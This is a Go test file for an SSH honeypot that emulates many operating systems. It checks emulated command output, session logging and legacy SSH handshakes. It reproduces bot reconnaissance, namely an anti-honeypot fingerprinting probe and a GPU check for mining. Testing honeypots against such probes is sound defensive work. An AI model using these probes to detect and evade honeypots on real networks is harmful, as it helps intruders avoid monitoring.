		runErr := sess.Run(tc.cmd)
		closeQuietly(sess)
		rc := 0
		if runErr != nil {
			if exitErr, ok := errors.AsType[*gossh.ExitError](runErr); ok {
				rc = exitErr.ExitStatus()
			} else {
				t.Fatalf("sess.Run(%q): %v", tc.cmd, runErr)
			}
		}
		if rc != tc.wantRC {
			t.Errorf("%q exit=%d want=%d stdout=%q stderr=%q", tc.cmd, rc, tc.wantRC, outBuf.String(), errBuf.String())
		}
		if tc.wantOut != "" && !strings.Contains(outBuf.String(), tc.wantOut) {
			t.Errorf("%q stdout=%q want=%q", tc.cmd, outBuf.String(), tc.wantOut)
		}
		if tc.wantErr != "" && !strings.Contains(errBuf.String(), tc.wantErr) {
			t.Errorf("%q stderr=%q want=%q", tc.cmd, errBuf.String(), tc.wantErr)
		}
	}
	sessions, err := st.ListSessions(ctx, 50)
	if err != nil {
		t.Fatal(err)
	}
	for _, sess := range sessions {
		if sess.LLMCalls != 0 {
			t.Errorf("session %s (%q) made %d LLM calls, want 0", sess.SID, sess.LoginCommand, sess.LLMCalls)
		}
	}
}

func TestSSHExecDfHeadAwkAllPersonas(t *testing.T) {
	// The first filesystem is what was mounted first: udev where
	// initramfs-tools made the initramfs (Ubuntu's df hides it, leaving /run),
	// devtmpfs where systemd before 254 did, and the root since. Red Star's
	// df puts the numbers of a long device name on a line of their own.
	const cmd = `df -h | head -n 2 | awk 'FNR == 2 {print $2;}'`

	solEnv, err := solaris11.New(map[string]*vfs.Node{
		"/":              {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
		"/usr":           {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
		"/usr/bin":       {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "bin", Size: 512},
		"/usr/sbin":      {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "bin", Size: 512},
		"/usr/bin/ksh93": {Mode: 0o555, Owner: "root", Group: "bin", Size: 64},
		"/usr/bin/sh":    {Mode: fs.ModeSymlink | 0o777, Owner: "root", Group: "root", Target: "ksh93"},
		"/usr/sbin/df":   {Mode: 0o555, Owner: "root", Group: "bin", Size: 64},
		"/usr/bin/head":  {Mode: 0o555, Owner: "root", Group: "bin", Size: 64},
		"/usr/bin/awk":   {Mode: 0o555, Owner: "root", Group: "bin", Size: 64},
	}, solaris11.Config{})
	if err != nil {
		t.Fatal(err)
	}
	debEnv, err := debianriscv.New(nil, debianriscv.Config{})
	if err != nil {
		t.Fatal(err)
	}
	ubEnv, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatal(err)
	}
	owEnv, err := openwrt.New(nil, openwrt.Config{})
	if err != nil {
		t.Fatal(err)
	}
	fbsdEnv, err := freebsdamd64.New(nil, freebsdamd64.Config{})
	if err != nil {
		t.Fatal(err)
	}
	obsdEnv, err := openbsdarm64.New(nil, openbsdarm64.Config{})
	if err != nil {
		t.Fatal(err)
	}
	haikuEnv, err := haiku.New(nil, haiku.Config{})
	if err != nil {
		t.Fatal(err)
	}
	winEnv, err := windows11.New(nil, windows11.Config{})
	if err != nil {
		t.Fatal(err)
	}
	fedEnv, err := fedora.New(nil, fedora.Config{})
	if err != nil {
		t.Fatal(err)
	}
	oeEnv, err := openeuler.New(nil, openeuler.Config{})
	if err != nil {
		t.Fatal(err)
	}
	suseEnv, err := opensuse.New(nil, opensuse.Config{})
	if err != nil {
		t.Fatal(err)
	}
	almaEnv, err := almalinux.New(nil, almalinux.Config{})
	if err != nil {
		t.Fatal(err)
	}
	astraEnv, err := astralinux.New(nil, astralinux.Config{})
	if err != nil {
		t.Fatal(err)
	}
	rsEnv, err := redstar.New(nil, redstar.Config{})
	if err != nil {
		t.Fatal(err)
	}
	vaxEnv, err := netbsdvax.New(nil, netbsdvax.Config{})
	if err != nil {
		t.Fatal(err)
	}
	aixEnv, err := aix73.New(nil, aix73.Config{})
	if err != nil {
		t.Fatal(err)
	}
	p9Env, err := plan9.New(nil, plan9.Config{})
	if err != nil {
		t.Fatal(err)
	}
	vmsEnv, err := openvms.New(nil, openvms.Config{})
	if err != nil {
		t.Fatal(err)
	}
	ultEnv, err := ultrix.New(nil, ultrix.Config{})
	if err != nil {
		t.Fatal(err)
	}
	infEnv, err := inferno.New(nil, inferno.Config{})
	if err != nil {
		t.Fatal(err)
	}
	arcaEnv, err := arcaos.New(nil, arcaos.Config{})
	if err != nil {
		t.Fatal(err)
	}

	origHostKey := *hostKeyFlag
	*hostKeyFlag = filepath.Join(t.TempDir(), "ssh_host_rsa_key")
	t.Cleanup(func() { *hostKeyFlag = origHostKey })

	cases := []struct {
		persona env.Persona
		name    string
		user    string
		check   sshExecCheck
	}{
		{name: "solaris11", persona: solEnv, user: "root", check: sshExecCheck{cmd: cmd, wantOut: "G\n", wantRC: 0}},
		{name: "debian-riscv", persona: debEnv, user: "root", check: sshExecCheck{cmd: cmd, wantOut: "3.9G\n", wantRC: 0}},
		{name: "ubuntu-amd64", persona: ubEnv, user: "root", check: sshExecCheck{cmd: cmd, wantOut: "6.3G\n", wantRC: 0}},
		{name: "fedora", persona: fedEnv, user: "root", check: sshExecCheck{cmd: cmd, wantOut: "450G\n", wantRC: 0}},
		{name: "openeuler-loongarch", persona: oeEnv, user: "root", check: sshExecCheck{cmd: cmd, wantOut: "440G\n", wantRC: 0}},
		{name: "opensuse-leap", persona: suseEnv, user: "root", check: sshExecCheck{cmd: cmd, wantOut: "878G\n", wantRC: 0}},
		{name: "almalinux-ua", persona: almaEnv, user: "root", check: sshExecCheck{cmd: cmd, wantOut: "4.0M\n", wantRC: 0}},
		{name: "astra-linux", persona: astraEnv, user: "root", check: sshExecCheck{cmd: cmd, wantOut: "32G\n", wantRC: 0}},
		{name: "redstar", persona: rsEnv, user: "root", check: sshExecCheck{cmd: cmd, wantOut: "\n", wantRC: 0}},
		{name: "openwrt", persona: owEnv, user: "root", check: sshExecCheck{cmd: cmd, wantOut: "5.5M\n", wantRC: 0}},
		{name: "freebsd-amd64", persona: fbsdEnv, user: "root", check: sshExecCheck{cmd: cmd, wantOut: "886G\n", wantRC: 0}},
		{name: "openbsd-arm64", persona: obsdEnv, user: "root", check: sshExecCheck{cmd: cmd, wantOut: "1005M\n", wantRC: 0}},
		{name: "netbsd-vax", persona: vaxEnv, user: "root", check: sshExecCheck{cmd: cmd, wantOut: "912M\n", wantRC: 0}},
		{name: "haiku", persona: haikuEnv, user: "user", check: sshExecCheck{cmd: cmd, wantOut: "---------------\n", wantRC: 0}},
		{
			name: "aix", persona: aixEnv, user: "root",
			check: sshExecCheck{cmd: cmd, wantErr: "df: Not a recognized flag: h", wantRC: 0},
		},
		{
			name: "ultrix", persona: ultEnv, user: "root",
			check: sshExecCheck{cmd: cmd, wantErr: "df: illegal option -- h", wantRC: 0},
		},
		{
			name: "windows11", persona: winEnv, user: "Administrator",
			check: sshExecCheck{cmd: cmd, wantErr: "is not recognized as an internal or external command", wantRC: 1},
		},
		{
			name: "plan9", persona: p9Env, user: "glenda",
			check: sshExecCheck{cmd: cmd, wantErr: "rc: df: 'df' does not exist", wantRC: 1}, /* any failure in a pipeline fails it */
		},
		{
			name: "inferno", persona: infEnv, user: "inferno",
			check: sshExecCheck{cmd: cmd, wantErr: "sh: df: './df' file does not exist", wantRC: 1},
		},
		{
			name: "openvms", persona: vmsEnv, user: "SYSTEM",
			check: sshExecCheck{cmd: cmd, wantErr: "%DCL-W-IVVERB", wantRC: 1},
		},
		{
			name: "arcaos", persona: arcaEnv, user: "root",
			check: sshExecCheck{cmd: cmd, wantOut: "20.0G", wantRC: 0},
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			verifySSHExecPersona(t, tc.name, tc.persona, tc.user, tc.persona.Info().SSHBanner, []sshExecCheck{tc.check})
		})
	}
}

func TestSSHExecAntiHoneypotProbeAllPOSIXPersonas(t *testing.T) {
	// Reproduces the real anti-honeypot probe from bots.atomdrift.org/s/7cd6f3d73716-3ea7
	// (nested sh -c printf, arithmetic, positional params, shell functions, and the
	// _filter_find_utility / _filter_try "$@" probe over uname/true/cat/sort/head/tail/wc/date).
	const utilityProbe = `sh -c '` +
		`_filter_try() { "$@" </dev/null >/dev/null 2>&1; }; ` +
		`_filter_find_utility() { _filter_name=$1; shift; if _filter_try "$_filter_name" "$@"; then return 0; fi; return 1; }; ` +
		`for _u in uname true cat sort head tail wc date; do ` +
		`if ! _filter_find_utility "$_u"; then printf "%s\n" "utility-failed:$_u"; exit 1; fi; ` +
		`done; ` +
		`printf "%s\n" utilities-ok'`

	checks := []sshExecCheck{
		{
			cmd:     `sh -c 'printf '\''\n%s|%s\n'\'' '\''probe_math'\'' "$((295*949+64))"'`,
			wantOut: "probe_math|280019\n", wantRC: 0,
		},
		{
			cmd:     `sh -c 'set -- '\''arg1'\'' '\''arg2'\''; printf '\''\n%s|%s\n'\'' '\''probe_pos'\'' "$#|$1|$2"'`,
			wantOut: "probe_pos|2|arg1|arg2\n", wantRC: 0,
		},
		{
			cmd:     `sh -c 'f_chk() { printf '\''\n%s|%s\n'\'' '\''probe_fn'\'' "$1|$#"; }; f_chk val1'`,
			wantOut: "probe_fn|val1|1\n", wantRC: 0,
		},
		{
			cmd:     utilityProbe,
			wantOut: "utilities-ok\n", wantRC: 0,
		},
	}

	solNodes := map[string]*vfs.Node{
		"/":              {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
		"/dev":           {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
		"/dev/null":      {Mode: fs.ModeDevice | fs.ModeCharDevice | 0o666, Owner: "root", Group: "sys"},
		"/usr":           {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
		"/usr/bin":       {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "bin", Size: 512},
		"/usr/bin/ksh93": {Mode: 0o555, Owner: "root", Group: "bin", Size: 64},
		"/usr/bin/sh":    {Mode: fs.ModeSymlink | 0o777, Owner: "root", Group: "root", Target: "ksh93"},
	}
	for _, bin := range []string{"uname", "true", "cat", "sort", "head", "tail", "wc", "date"} {
		solNodes["/usr/bin/"+bin] = &vfs.Node{Mode: 0o555, Owner: "root", Group: "bin", Size: 64}
	}

	mustPersona := func(p env.Persona, err error) env.Persona {
		t.Helper()
		if err != nil {
			t.Fatal(err)
		}
		return p
	}
	personas := []struct {
		persona env.Persona
		name    string
		user    string
	}{
		{name: "solaris11", user: "root", persona: mustPersona(solaris11.New(solNodes, solaris11.Config{}))},
		{name: "debian-riscv", user: "root", persona: mustPersona(debianriscv.New(nil, debianriscv.Config{}))},
		{name: "raspios", user: "pi", persona: mustPersona(raspios.New(nil, raspios.Config{}))},
		{name: "ubuntu-amd64", user: "root", persona: mustPersona(ubuntuamd64.New(nil, ubuntuamd64.Config{}))},
		{name: "fedora", user: "root", persona: mustPersona(fedora.New(nil, fedora.Config{}))},
		{name: "openeuler-loongarch", user: "root", persona: mustPersona(openeuler.New(nil, openeuler.Config{}))},
		{name: "opensuse-leap", user: "root", persona: mustPersona(opensuse.New(nil, opensuse.Config{}))},
		{name: "almalinux-ua", user: "root", persona: mustPersona(almalinux.New(nil, almalinux.Config{}))},
		{name: "astra-linux", user: "root", persona: mustPersona(astralinux.New(nil, astralinux.Config{}))},
		{name: "redstar", user: "root", persona: mustPersona(redstar.New(nil, redstar.Config{}))},
		{name: "openwrt", user: "root", persona: mustPersona(openwrt.New(nil, openwrt.Config{}))},
		{name: "freebsd-amd64", user: "root", persona: mustPersona(freebsdamd64.New(nil, freebsdamd64.Config{}))},
		{name: "openbsd-arm64", user: "root", persona: mustPersona(openbsdarm64.New(nil, openbsdarm64.Config{}))},
		{name: "netbsd-vax", user: "root", persona: mustPersona(netbsdvax.New(nil, netbsdvax.Config{}))},
		{name: "haiku", user: "user", persona: mustPersona(haiku.New(nil, haiku.Config{}))},
		{name: "aix", user: "root", persona: mustPersona(aix73.New(nil, aix73.Config{}))},
		{name: "unicos", user: "dkowalsk", persona: mustPersona(unicos.New(nil, unicos.Config{}))},
		{name: "zos", user: "kmorgan", persona: mustPersona(zos.New(nil, zos.Config{}))},
		{name: "os400", user: "dmueller", persona: mustPersona(os400.New(nil, os400.Config{}))},
		// jkrueger's login shell is bash; the other ArcaOS accounts get CMD.EXE.
		{name: "arcaos", user: "jkrueger", persona: mustPersona(arcaos.New(nil, arcaos.Config{}))},
	}

	origHostKey := *hostKeyFlag
	*hostKeyFlag = filepath.Join(t.TempDir(), "ssh_host_rsa_key")
	t.Cleanup(func() { *hostKeyFlag = origHostKey })

	for _, tc := range personas {
		t.Run(tc.name, func(t *testing.T) {
			verifySSHExecPersona(t, tc.name, tc.persona, tc.user, tc.persona.Info().SSHBanner, checks)
		})
	}
}

// TestSSHExecAntiHoneypotProbeUltrix sends the same probe to ULTRIX, whose
// Bourne shell knows neither functions nor $(( )), and which has no printf.
func TestSSHExecAntiHoneypotProbeUltrix(t *testing.T) {
	p, err := ultrix.New(nil, ultrix.Config{})
	if err != nil {
		t.Fatal(err)
	}
	verifySSHExecPersona(t, "ultrix", p, "root", p.Info().SSHBanner, []sshExecCheck{
		{cmd: `sh -c 'printf '\''\n%s|%s\n'\'' '\''probe_math'\'' "$((295*949+64))"'`, wantErr: "printf: not found", wantRC: 1},
		{cmd: `sh -c 'f_chk() { echo "$1|$#"; }; f_chk val1'`, wantErr: "syntax error", wantRC: 2},
	})
}

func TestSSHExecChronologicalStdStreams(t *testing.T) {
	ctx := t.Context()
	tmpDir := t.TempDir()
	st, err := store.Open(ctx, filepath.Join(tmpDir, "sessions.db"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = st.Close() })

	rpiEnv, err := raspios.New(nil, raspios.Config{})
	if err != nil {
		t.Fatal(err)
	}
	deck := holodeck.New(holodeck.Config{
		Store:        st,
		Env:          rpiEnv,
		AuthBehavior: holodeck.AuthFirst,
		NodeConfig:   personality.NodeConfig{OS: "raspios"},
	})
	origHostKey := *hostKeyFlag
	*hostKeyFlag = filepath.Join(tmpDir, "ssh_host_rsa_key")
	t.Cleanup(func() { *hostKeyFlag = origHostKey })

	srv, err := buildSSHServer(deck, rpiEnv)
	if err != nil {
		t.Fatalf("buildSSHServer: %v", err)
	}
	ln := newPipeListener()
	go func() { _ = srv.Serve(ln) }() //nolint:errcheck // closed at cleanup
	t.Cleanup(func() { closeQuietly(srv) })

	client, err := ln.dialSSH(&gossh.ClientConfig{
		User:            "user",
		Auth:            []gossh.AuthMethod{gossh.Password("secret")},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(), //nolint:gosec // test loopback server
	})
	if err != nil {
		t.Fatalf("dialSSH: %v", err)
	}
	defer client.Close() //nolint:errcheck // test cleanup

	sess, err := client.NewSession()
	if err != nil {
		t.Fatalf("NewSession: %v", err)
	}
	var stdout, stderr bytes.Buffer
	sess.Stdout = &stdout
	sess.Stderr = &stderr
	cmd := `nvidia-smi -q | grep "Product Name" | awk '{print $4}' | grep . -c `
	if err := sess.Run(cmd); err == nil {
		t.Fatalf("expected non-zero exit for %q", cmd)
	}
	_ = sess.Close()
	deck.WaitSessions(5 * time.Second)

	if stdout.String() != "0\n" || stderr.String() != "bash: line 1: nvidia-smi: command not found\n" {
		t.Fatalf("wire streams mismatch: stdout=%q stderr=%q", stdout.String(), stderr.String())
	}
	sessions, err := st.ListSessions(ctx, 10)
	if err != nil || len(sessions) != 1 {
		t.Fatalf("ListSessions: %+v, %v", sessions, err)
	}
	events, err := st.ListEvents(ctx, sessions[0].SID)
	if err != nil {
		t.Fatalf("ListEvents: %v", err)
	}
	want := "bash: line 1: nvidia-smi: command not found\n0\n"
	if len(events) != 1 || events[0].ExitCode != 1 || events[0].Output != want {
		t.Fatalf("recorded event mismatch: %+v, want exit=1 output=%q", events, want)
	}
}

func TestDropbearLegacySSHConfigAndHandshake(t *testing.T) {
	hiEnv, err := hisilicon.New(nil, hisilicon.Config{})
	if err != nil {
		t.Fatalf("hisilicon.New: %v", err)
	}
	info := hiEnv.Info()
	if got := sshProfileFor(info); got != sshProfileDropbearLegacy {
		t.Fatalf("sshProfileFor(hisilicon) = %v, want sshProfileDropbearLegacy", got)
	}

	cfg := personaSSHConfig(nil, info)
	for _, forbidden := range []string{
		gossh.KeyExchangeDHGEXSHA256,
		gossh.InsecureKeyExchangeDHGEXSHA1,
		gossh.KeyExchangeMLKEM768X25519,
	} {
		if slices.Contains(cfg.KeyExchanges, forbidden) {
			t.Errorf("Dropbear 2015.67 KEX must not advertise %q: %v", forbidden, cfg.KeyExchanges)
		}
	}
	for _, want := range []string{
		"curve25519-sha256@libssh.org",
		gossh.KeyExchangeECDHP256,
		gossh.InsecureKeyExchangeDH14SHA1,
		gossh.InsecureKeyExchangeDH1SHA1,
	} {
		if !slices.Contains(cfg.KeyExchanges, want) {
			t.Errorf("Dropbear 2015.67 KEX missing %q: %v", want, cfg.KeyExchanges)
		}
	}

	tmpDir := t.TempDir()
	st, err := store.Open(t.Context(), filepath.Join(tmpDir, "test.db"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = st.Close() })

	deck := holodeck.New(holodeck.Config{
		Store:        st,
		Env:          hiEnv,
		AuthBehavior: holodeck.AuthFirst,
		NodeConfig:   personality.NodeConfig{OS: "hisilicon-dvr"},
	})
	origHostKey := *hostKeyFlag
	*hostKeyFlag = filepath.Join(tmpDir, "ssh_host_rsa_key")
	t.Cleanup(func() { *hostKeyFlag = origHostKey })

	srv, err := buildSSHServer(deck, hiEnv)
	if err != nil {
		t.Fatalf("buildSSHServer: %v", err)
	}
	ln := newPipeListener()
	go func() { _ = srv.Serve(ln) }() //nolint:errcheck // closed at cleanup
	t.Cleanup(func() { closeQuietly(srv) })

	// Default modern client succeeds (via ecdsa-sha2-nistp256 and curve25519/ecdh).
	client, err := ln.dialSSH(&gossh.ClientConfig{
		User:            "root",
		Auth:            []gossh.AuthMethod{gossh.Password("123")},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(), //nolint:gosec // test loopback server
	})
	if err != nil {
		t.Fatalf("default Go client handshake against Dropbear 2015.67 failed: %v", err)
	}
	_ = client.Close()

	// Legacy ssh-rsa client succeeds.
	rsaClient, err := ln.dialSSH(&gossh.ClientConfig{
		User:              "root",
		Auth:              []gossh.AuthMethod{gossh.Password("123")},
		HostKeyAlgorithms: []string{gossh.KeyAlgoRSA},
		HostKeyCallback:   gossh.InsecureIgnoreHostKey(), //nolint:gosec // test loopback server
	})
	if err != nil {
		t.Fatalf("legacy ssh-rsa client handshake failed: %v", err)
	}
	_ = rsaClient.Close()

	// Post-2020 algorithms (rsa-sha2-512, rsa-sha2-256, ssh-ed25519) must not be offered.
	for _, disallowed := range []string{gossh.KeyAlgoRSASHA512, gossh.KeyAlgoRSASHA256, gossh.KeyAlgoED25519} {
		c, dialErr := ln.dialSSH(&gossh.ClientConfig{
			User:              "root",
			Auth:              []gossh.AuthMethod{gossh.Password("123")},
			HostKeyAlgorithms: []string{disallowed},
			HostKeyCallback:   gossh.InsecureIgnoreHostKey(), //nolint:gosec // test loopback server
		})
		if dialErr == nil {
			_ = c.Close()
			t.Errorf("Dropbear 2015.67 unexpectedly negotiated disallowed host key algorithm %q", disallowed)
		}
	}
}

func TestWindowsSSHLooseCryptoAndBannerCapture(t *testing.T) {
	builders := []struct {
		name string
		fn   func() (*windows11.Env, error)
	}{
		{"windows11", func() (*windows11.Env, error) { return windows11.New(nil, windows11.Config{}) }},
		{"windows-xp", func() (*windows11.Env, error) { return windows11.NewXP(nil, windows11.Config{}) }},
		{"windows-server-2022", func() (*windows11.Env, error) { return windows11.NewServer2022(nil, windows11.Config{}) }},
		{"windows-server-2025", func() (*windows11.Env, error) { return windows11.NewServer2025(nil, windows11.Config{}) }},
		{"windows-311", func() (*windows11.Env, error) { return windows11.NewWin311(nil, windows11.Config{}) }},
		{"windows-95", func() (*windows11.Env, error) { return windows11.NewWin95(nil, windows11.Config{}) }},
		{"windows-nt-351", func() (*windows11.Env, error) { return windows11.NewNT351(nil, windows11.Config{}) }},
		{"windows-nt-40", func() (*windows11.Env, error) { return windows11.NewNT40(nil, windows11.Config{}) }},
	}
	for _, tc := range builders {
		wEnv, err := tc.fn()
		if err != nil {
			t.Fatalf("init %s: %v", tc.name, err)
		}
		info := wEnv.Info()
		if got := sshProfileFor(info); got != sshProfileWindowsCompat {
			t.Errorf("%s: sshProfileFor = %v, want sshProfileWindowsCompat", tc.name, got)
		}
		if useLegacyHostKeys(info) {
			t.Errorf("%s: useLegacyHostKeys = true, want false", tc.name)
		}
		if !info.SupportsTelnet() {
			t.Errorf("%s: expected SupportsTelnet() = true", tc.name)
		}
	}

	// Verify both modern (Ed25519 + Curve25519 + AES-GCM) and legacy (ssh-rsa + DH14-SHA1 + AES-CBC)
	// SSH clients succeed against a vintage Windows flavor AND each handshake records an SSH BANNER event.
	w311, err := windows11.NewWin311(nil, windows11.Config{})
	if err != nil {
		t.Fatalf("NewWin311: %v", err)
	}
	tmpDir := t.TempDir()
	st, err := store.Open(t.Context(), filepath.Join(tmpDir, "test.db"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		if cErr := st.Close(); cErr != nil {
			t.Errorf("close store: %v", cErr)
		}
	})

	var reqHookCalls atomic.Int32
	deck := holodeck.New(holodeck.Config{
		Store:        st,
		Env:          w311,
		AuthBehavior: holodeck.AuthFirst,
		OnRequest:    func() { reqHookCalls.Add(1) },
		NodeConfig:   personality.NodeConfig{OS: "windows-311"},
	})
	origHostKey := *hostKeyFlag
	*hostKeyFlag = filepath.Join(tmpDir, "ssh_host_rsa_key")
	t.Cleanup(func() { *hostKeyFlag = origHostKey })

	srv, err := buildSSHServer(deck, w311)
	if err != nil {
		t.Fatalf("buildSSHServer: %v", err)
	}
	ln := newPipeListener()
	go func() { _ = srv.Serve(ln) }() //nolint:errcheck // closed at cleanup
	t.Cleanup(func() { closeQuietly(srv) })

	modernClient, err := ln.dialSSH(&gossh.ClientConfig{
		User:              "Administrator",
		Auth:              []gossh.AuthMethod{gossh.Password("pass123")},
		HostKeyAlgorithms: []string{gossh.KeyAlgoED25519},
		Config: gossh.Config{
			KeyExchanges: []string{gossh.KeyExchangeCurve25519},
			Ciphers:      []string{gossh.CipherAES128GCM},
		},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(),
	})
	if err != nil {
		t.Fatalf("modern client handshake against windows-311 failed: %v", err)
	}
	if err := modernClient.Close(); err != nil && !errors.Is(err, io.EOF) && !errors.Is(err, net.ErrClosed) {
		t.Errorf("close modern client: %v", err)
	}

	legacyClient, err := ln.dialSSH(&gossh.ClientConfig{
		User:              "Administrator",
		Auth:              []gossh.AuthMethod{gossh.Password("pass123")},
		HostKeyAlgorithms: []string{gossh.KeyAlgoRSA},
		Config: gossh.Config{
			KeyExchanges: []string{gossh.InsecureKeyExchangeDH14SHA1},
			Ciphers:      []string{gossh.InsecureCipherAES128CBC},
			MACs:         []string{gossh.HMACSHA1},
		},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(),
	})
	if err != nil {
		t.Fatalf("legacy client handshake against windows-311 failed: %v", err)
	}
	if err := legacyClient.Close(); err != nil && !errors.Is(err, io.EOF) && !errors.Is(err, net.ErrClosed) {
		t.Errorf("close legacy client: %v", err)
	}

	recs, err := st.ListUnsyncedRequestRecords(t.Context(), 10)
	if err != nil {
		t.Fatalf("ListUnsyncedRequestRecords: %v", err)
	}
	if len(recs) < 2 {
		t.Fatalf("expected >= 2 recorded SSH banner events, got %d: %+v", len(recs), recs)
	}
	if recs[0].Protocol != "ssh" || recs[0].Method != "BANNER" || recs[0].Target != w311.Info().SSHBanner {
		t.Errorf("unexpected banner record: %+v", recs[0])
	}
	if reqHookCalls.Load() < 2 {
		t.Errorf("expected OnRequest hook called >= 2 times, got %d", reqHookCalls.Load())
	}
}

type deadlineConn struct {
	net.Conn

	at time.Time
}

func (c *deadlineConn) SetDeadline(t time.Time) error { c.at = t; return nil }

// TestSleepHoldsConnection checks that the idle timeout spares a client whose
// program sleeps, up to the longest session.
func TestSleepHoldsConnection(t *testing.T) {
	t.Parallel()
	raw := &deadlineConn{}
	now := time.Now()
	c := &loggingConn{Conn: raw, stats: &connStats{startedAt: now}}
	for _, tt := range []struct{ sleep, want time.Duration }{
		{0, sshIdleTimeout},
		{time.Hour, time.Hour + sshIdleTimeout},
		{clock.Forever, clock.MaxSession},
	} {
		c.hold(tt.sleep)
		_ = c.SetDeadline(now.Add(sshIdleTimeout)) //nolint:errcheck // always nil
		if got := raw.at.Sub(now).Round(time.Minute); got != tt.want {
			t.Errorf("sleep %v: the connection ends after %v, want %v", tt.sleep, got, tt.want)
		}
	}
}
